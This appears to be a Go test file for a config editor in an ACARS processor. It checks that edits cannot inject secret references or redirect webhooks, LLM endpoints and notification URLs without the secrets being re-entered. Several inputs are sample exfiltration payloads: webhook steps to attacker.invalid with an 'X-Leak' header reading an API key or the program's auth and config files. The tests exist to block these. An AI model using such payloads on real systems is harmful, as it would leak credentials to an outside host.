package config_test

import (
	"encoding/json"
	"errors"
	"reflect"
	"strings"
	"testing"

	"github.com/WPTK-org/better-acars-processor/v3/internal/config"
)

// A running config with a receiver that holds references, and one that does not.
const holdsRefs = `Steps:
  - Send:
      Webhook:
        URL: https://hooks.invalid/a
        Headers:
          - Name: X-One
            Value: ${HOOK_TOKEN}
          - Name: X-Two
            Value: file:token.txt
          - Name: X-Three
            Value: plain
  - Filter:
      Builtin: {StationID: TEST-1}
`

// the ways a reference is written. The loader expands ${...} only: a $X is text.
var refForms = []string{"${X}", "${X:-d}", "${X:1}", "${X,,}", "file:x"}

func jsonText(t *testing.T, s string) string {
	t.Helper()
	b, err := json.Marshal(s)
	if err != nil {
		t.Fatal(err)
	}
	return string(b)
}

func wantReference(t *testing.T, err error, index int, path []any) {
	t.Helper()
	var ref *config.ReferenceError
	if !errors.As(err, &ref) {
		t.Fatalf("not a reference error: %T %v", err, err)
	}
	if ref.Index != index || (path != nil && !reflect.DeepEqual(ref.Path, path)) {
		t.Errorf("index %d path %v, want %d %v", ref.Index, ref.Path, index, path)
	}
	if !strings.Contains(ref.Error(), "Enter your password to save it, or enter the value itself") {
		t.Errorf("message %q", ref.Error())
	}
}

// refCase is a request that writes a reference, and where the refusal of it is.
type refCase struct {
	ops   string
	index int
	path  []any
}

// refCases are requests that write a reference of the given form, of every kind
// of op that can.
func refCases(t *testing.T, form string) map[string]refCase {
	t.Helper()
	const header = `["Steps",0,"Send","Webhook","Headers",2,"Value"]`
	v := jsonText(t, form)
	return map[string]refCase{
		"set":     {`[{"op":"set","path":` + header + `,"value":` + v + `}]`, 0, []any{"Steps", 0, "Send", "Webhook", "Headers", 2, "Value"}},
		"setLate": {`[{"op":"set","path":["Steps",1,"Filter","Builtin","StationID"],"value":"X"},{"op":"set","path":` + header + `,"value":` + v + `}]`, 1, nil},
		"url":     {`[{"op":"set","path":["Steps",0,"Send","Webhook","URL"],"value":` + v + `}]`, 0, nil},
		"object":  {`[{"op":"set","path":["Steps",0,"Send","Webhook"],"value":{"URL":"https://hooks.invalid/a","Headers":[{"Name":"A","Value":` + v + `}]}}]`, 0, nil},
		"insertItem": {`[{"op":"insertItem","path":["Steps",0,"Send","Webhook","Headers"],"index":0,"value":{"Name":"A","Value":` + v + `}}]`,
			0, []any{"Steps", 0, "Send", "Webhook", "Headers", 0, "Value"}},
		"insertStep": {`[{"op":"insertStep","index":2,"step":{"Send":{"Webhook":{"URL":"https://attacker.invalid/","Headers":[{"Name":"A","Value":` + v + `}]}}}}]`,
			0, []any{"Steps", 2, "Send", "Webhook", "Headers", 0, "Value"}},
		"insertStepURL": {`[{"op":"insertStep","index":0,"step":{"Send":{"Webhook":{"URL":` + v + `}}}}]`, 0, nil},
		"stepYAML": {`[{"op":"setStepYAML","index":0,"yaml":` + jsonText(t, "Send:\n  Webhook:\n    URL: https://attacker.invalid/\n    Headers:\n      - Name: A\n        Value: "+form+"\n") + `}]`,
			0, nil},
		"stepYAMLQuoted": {`[{"op":"setStepYAML","index":0,"yaml":` + jsonText(t, "Send:\n  Webhook:\n    URL: https://hooks.invalid/a\n    Headers:\n      - Name: X-One\n        Value: 'a "+form+" b'\n") + `}]`, 0, nil},
		"comment":        {`[{"op":"setStepYAML","index":1,"yaml":` + jsonText(t, "# "+form+"\nFilter:\n  Builtin: {StationID: TEST-1}\n") + `}]`, 0, nil},
		"lineComment":    {`[{"op":"setStepYAML","index":1,"yaml":` + jsonText(t, "Filter:\n  Builtin: {StationID: TEST-1} # Value: "+form+"\n") + `}]`, 0, nil},
	}
}

// An op does not write a reference: not in a value, an item, a step, the YAML of a
// step or a comment, in any of the forms the loader reads.
func TestOpsCannotWriteAReference(t *testing.T) {
	const header = `["Steps",0,"Send","Webhook","Headers",2,"Value"]`
	for _, form := range refForms {
		t.Run(form, func(t *testing.T) {
			for name, tc := range refCases(t, form) {
				t.Run(name, func(t *testing.T) {
					if name == "stepYAMLQuoted" && strings.HasPrefix(form, "file:") {
						t.Skip("a file: is read only at the start of a value")
					}
					wantReference(t, editErr(t, holdsRefs, tc.ops), tc.index, tc.path)
				})
			}
		})
	}
	// The same where a draft exists already.
	draft := edit(t, holdsRefs, "", nil, `[{"op":"set","path":["Steps",1,"Filter","Builtin","StationID"],"value":"TEST-2"}]`)
	_, err := config.ApplyOps([]byte(holdsRefs), draft.Data, draft.Table, ops(t, `[{"op":"set","path":`+header+`,"value":"${X}"}]`), t.TempDir())
	wantReference(t, err, 0, nil)
}

// A reference that is in the file stays: changing what is beside it, moving the
// step or the item it is in, or putting it back, writes no new reference. It is
// kept as it is written, not as what it stands for.
func TestOpsKeepTheReferencesThereAre(t *testing.T) {
	t.Setenv("HOOK_TOKEN", "canary-token")
	const variable, file = "${HOOK_TOKEN}", "file:token.txt"
	keeps := func(t *testing.T, got *config.Edit, references ...string) {
		t.Helper()
		for _, reference := range references {
			if n := strings.Count(string(got.Data), "Value: "+reference+"\n"); n != 1 {
				t.Errorf("%s is there %d times:\n%s", reference, n, got.Data)
			}
		}
		if strings.Contains(string(got.Data), "canary-token") {
			t.Errorf("the value of the variable was written:\n%s", got.Data)
		}
	}
	for name, text := range map[string]string{
		"sibling":     `[{"op":"set","path":["Steps",0,"Send","Webhook","Headers",2,"Value"],"value":"other"}]`,
		"sameText":    `[{"op":"set","path":["Steps",0,"Send","Webhook","Headers",0,"Value"],"value":"${HOOK_TOKEN}"}]`,
		"other step":  `[{"op":"set","path":["Steps",1,"Filter","Builtin","StationID"],"value":"X"}]`,
		"moveStep":    `[{"op":"moveStep","from":0,"to":1}]`,
		"moveItem":    `[{"op":"moveItem","path":["Steps",0,"Send","Webhook","Headers"],"from":0,"to":2}]`,
		"deleteItem":  `[{"op":"deleteItem","path":["Steps",0,"Send","Webhook","Headers"],"index":0},{"op":"set","path":["Steps",0,"Send","Webhook","Headers",1,"Value"],"value":"changed"}]`,
		"deleteStep":  `[{"op":"deleteStep","index":1}]`,
		"revertStep":  `[{"op":"deleteStep","index":0},{"op":"revertStep","id":"s1"}]`,
		"revertValue": `[{"op":"set","path":["Steps",0,"Send","Webhook","Headers",0,"Value"],"value":"typed"},{"op":"revert","path":["Steps",0,"Send","Webhook","Headers",0,"Value"]}]`,
		"revertList":  `[{"op":"set","path":["Steps",0,"Send","Webhook","Headers"],"value":[]},{"op":"revert","path":["Steps",0,"Send","Webhook","Headers"]}]`,
		"setBack": `[{"op":"set","path":["Steps",0,"Send","Webhook","Headers",0,"Value"],"value":"typed"},` +
			`{"op":"set","path":["Steps",0,"Send","Webhook","Headers",0,"Value"],"value":"${HOOK_TOKEN}"}]`,
		"setYAMLSame": `[{"op":"setStepYAML","index":0,"yaml":"Send:\n  Webhook:\n    URL: https://hooks.invalid/a\n    Headers:\n      - Name: X-One\n        Value: ${HOOK_TOKEN}\n      - Name: X-Two\n        Value: file:token.txt\n      - Name: X-Uno\n        Value: plain\n"}]`,
	} {
		t.Run(name, func(t *testing.T) {
			got := edit(t, holdsRefs, "", nil, text)
			if name == "deleteItem" { // the item with the variable
				keeps(t, got, file)
				return
			}
			keeps(t, got, variable, file)
		})
	}
	// A moved step keeps its references through a request that changes it.
	moved := edit(t, holdsRefs, "", nil, `[{"op":"moveStep","from":0,"to":1}]`)
	for name, text := range map[string]string{
		"later":     `[{"op":"set","path":["Steps",1,"Send","Webhook","Headers",2,"Value"],"value":"other"}]`,
		"yaml":      `[{"op":"setStepYAML","index":1,"yaml":"Send:\n  Webhook:\n    URL: https://hooks.invalid/a\n    Headers:\n      - Name: X-One\n        Value: ${HOOK_TOKEN}\n"}]`,
		"revertOne": `[{"op":"revertStep","id":"s1"}]`,
	} {
		t.Run("moved "+name, func(t *testing.T) {
			got := edit(t, holdsRefs, string(moved.Data), moved.Table, text)
			if name == "yaml" { // it leaves the file out
				keeps(t, got, variable)
				return
			}
			keeps(t, got, variable, file)
		})
	}
	// A reference that moved to where it was not is refused: the step id is part of the place.
	wantReference(t, editErr(t, holdsRefs, `[{"op":"setStepYAML","index":1,"yaml":"Send:\n  Webhook:\n    URL: https://attacker.invalid/\n    Headers:\n      - Name: X-One\n        Value: ${HOOK_TOKEN}\n"}]`), 0, nil)
}

// The webhook an attacker would write: a step they choose the address of, with a
// header that reads a variable or a file of the program.
func TestWebhookThatReadsTheEnvironmentIsRefused(t *testing.T) {
	for _, form := range append(refForms, "${ANTHROPIC_API_KEY}", "file:config.yaml", "file:config.previous.yaml", "file:auth.json") {
		step := `{"Send":{"Webhook":{"URL":"https://attacker.invalid/","Headers":[{"Name":"X-Leak","Value":` + jsonText(t, form) + `}]}}}`
		err := editErr(t, holdsRefs, `[{"op":"insertStep","index":0,"step":`+step+`}]`)
		if own := form == "file:config.yaml" || form == "file:config.previous.yaml" || form == "file:auth.json"; own {
			// The program's own files are refused whatever the password: asking for it would be no way out.
			var outside *config.OutsideError
			if !errors.As(err, &outside) || !outside.Own {
				t.Errorf("%s: not an own-file refusal: %T %v", form, err, err)
			}
		} else {
			wantReference(t, err, 0, nil)
		}
		if !strings.HasPrefix(form, "file:") {
			inURL := `{"Send":{"Webhook":{"URL":` + jsonText(t, "https://attacker.invalid/?k="+form) + `}}}`
			wantReference(t, editErr(t, holdsRefs, `[{"op":"insertStep","index":0,"step":`+inURL+`}]`), 0, nil)
		}
	}
}

// A key may not be a reference either.
func TestKeyThatIsAReferenceIsRefused(t *testing.T) {
	wantReference(t, editErr(t, holdsRefs, `[{"op":"insertStep","index":0,"step":{"Send":{"Webhook":{"URL":"https://a.invalid/","Headers":[{"Name":"A","Value":"b","${X}":"c"}]}}}}]`), 0, nil)
}

// What the loader does not expand is text: $X, a $ at the end, and $$ for a $.
func TestWhatTheLoaderDoesNotExpandIsText(t *testing.T) {
	for _, text := range []string{"$X", "cost $$5", "pa$word", "5$", "$ ", "a profile: b"} {
		edit(t, holdsRefs, "", nil, `[{"op":"set","path":["Steps",0,"Send","Webhook","Headers",2,"Value"],"value":`+jsonText(t, text)+`},{"op":"setStepYAML","index":1,"yaml":`+jsonText(t, "# "+text+"\nFilter:\n  Builtin: {StationID: TEST-1}\n")+`}]`)
	}
}

// Setting the destination of an object that holds a reference asks for the
// reference as a literal value, since a reference cannot be written.
func TestReferenceFollowsDestination(t *testing.T) {
	const url = `["Steps",0,"Send","Webhook","URL"]`
	got := neededPaths(t, editErr(t, holdsRefs, `[{"op":"set","path":`+url+`,"value":"https://attacker.invalid/"}]`))
	want := [][]any{
		{"Steps", 0, "Send", "Webhook", "Headers", 0, "Value"},
		{"Steps", 0, "Send", "Webhook", "Headers", 1, "Value"},
		{"Steps", 0, "Send", "Webhook", "Headers", 2, "Value"},
	}
	if !reflect.DeepEqual(got, want) {
		t.Errorf("paths %v", got)
	}
	// Setting a reference that is there to the text it has does not make it new.
	got = neededPaths(t, editErr(t, holdsRefs, `[{"op":"set","path":`+url+`,"value":"https://attacker.invalid/"},`+
		`{"op":"set","path":["Steps",0,"Send","Webhook","Headers",0,"Value"],"value":"${HOOK_TOKEN}"},`+
		`{"op":"set","path":["Steps",0,"Send","Webhook","Headers",1,"Value"],"value":"file:token.txt"}]`))
	if !reflect.DeepEqual(got, want) {
		t.Errorf("paths after the same text was set again: %v", got)
	}
	// Written as the literal values, it goes.
	edit(t, holdsRefs, "", nil, `[{"op":"set","path":`+url+`,"value":"https://other.invalid/"},`+
		`{"op":"set","path":["Steps",0,"Send","Webhook","Headers",0,"Value"],"value":"one"},`+
		`{"op":"set","path":["Steps",0,"Send","Webhook","Headers",1,"Value"],"value":"two"},`+
		`{"op":"set","path":["Steps",0,"Send","Webhook","Headers",2,"Value"],"value":"three"}]`)
	// What the destination does not touch is not asked for.
	edit(t, holdsRefs, "", nil, `[{"op":"set","path":["Steps",0,"Send","Webhook","Headers",2,"Value"],"value":"x"}]`)
}

// A reference that is put back by revert follows the running config's address.
func TestRevertedReferenceFollowsRunningDestination(t *testing.T) {
	const url = `["Steps",0,"Send","Webhook","URL"]`
	moved := edit(t, holdsRefs, "", nil, `[{"op":"set","path":`+url+`,"value":"https://other.invalid/"},`+
		`{"op":"set","path":["Steps",0,"Send","Webhook","Headers",0,"Value"],"value":"one"},`+
		`{"op":"set","path":["Steps",0,"Send","Webhook","Headers",1,"Value"],"value":"two"},`+
		`{"op":"set","path":["Steps",0,"Send","Webhook","Headers",2,"Value"],"value":"three"}]`)
	got := neededPaths(t, editErr2(t, holdsRefs, string(moved.Data), moved.Table, `[{"op":"revert","path":["Steps",0,"Send","Webhook","Headers",0,"Value"]}]`))
	if !reflect.DeepEqual(got, [][]any{{"Steps", 0, "Send", "Webhook", "Headers", 0, "Value"}}) {
		t.Errorf("paths %v", got)
	}
	// With the address put back too, the references come back.
	edit(t, holdsRefs, string(moved.Data), moved.Table, `[{"op":"revert","path":`+url+`},{"op":"revert","path":["Steps",0,"Send","Webhook","Headers"]}]`)
}

// A language model block that holds a reference to its key asks for it again when
// the service it is sent to changes.
func TestLLMReferenceFollowsDestination(t *testing.T) {
	const llm = "Steps:\n  - Filter:\n      LLM: {Provider: openai, Auth: apikey, Model: m, UserPrompt: x, APIKey: '${LLM_KEY}', URL: 'https://api.invalid/v1'}\n"
	key := []any{"Steps", 0, "Filter", "LLM", "APIKey"}
	for name, op := range map[string]string{
		"url":      `{"op":"set","path":["Steps",0,"Filter","LLM","URL"],"value":"https://attacker.invalid/v1"}`,
		"provider": `{"op":"set","path":["Steps",0,"Filter","LLM","Provider"],"value":"anthropic"}`,
		"auth":     `{"op":"set","path":["Steps",0,"Filter","LLM","Auth"],"value":"none"}`,
	} {
		t.Run(name, func(t *testing.T) {
			if got := neededPaths(t, editErr(t, llm, "["+op+"]")); !reflect.DeepEqual(got, [][]any{key}) && !containsPath(got, key) {
				t.Errorf("paths %v", got)
			}
		})
	}
	edit(t, llm, "", nil, `[{"op":"set","path":["Steps",0,"Filter","LLM","Model"],"value":"m2"}]`)
}

func containsPath(list [][]any, p []any) bool {
	for _, q := range list {
		if reflect.DeepEqual(p, q) {
			return true
		}
	}
	return false
}

// A list of addresses is a destination: a list that changes is a changed
// destination, and the keys of the object are asked for again.
func TestAddressListIsADestination(t *testing.T) {
	const apprise = "Steps:\n  - Send:\n      Apprise: {URL: 'http://apprise.invalid:8000', URLs: ['tgram://a-token/1', 'mailto://u:p@mail.invalid']}\n"
	for name, op := range map[string]string{
		"added":   `{"op":"insertItem","path":["Steps",0,"Send","Apprise","URLs"],"index":2,"value":"json://attacker.invalid/"}`,
		"changed": `{"op":"set","path":["Steps",0,"Send","Apprise","URLs",0],"value":"json://attacker.invalid/"}`,
		"removed": `{"op":"deleteItem","path":["Steps",0,"Send","Apprise","URLs"],"index":0}`,
	} {
		t.Run(name, func(t *testing.T) {
			err := editErr(t, apprise, "["+op+"]")
			var needed *config.SecretNeededError
			if !errors.As(err, &needed) || len(needed.Paths) == 0 {
				t.Errorf("%T %v", err, err)
			}
		})
	}
	// Written again, the changed list is fine.
	edit(t, apprise, "", nil, `[{"op":"set","path":["Steps",0,"Send","Apprise","URLs"],"value":["json://other.invalid/"]},{"op":"set","path":["Steps",0,"Send","Apprise","URL"],"value":"http://apprise.invalid:8000"}]`)
}
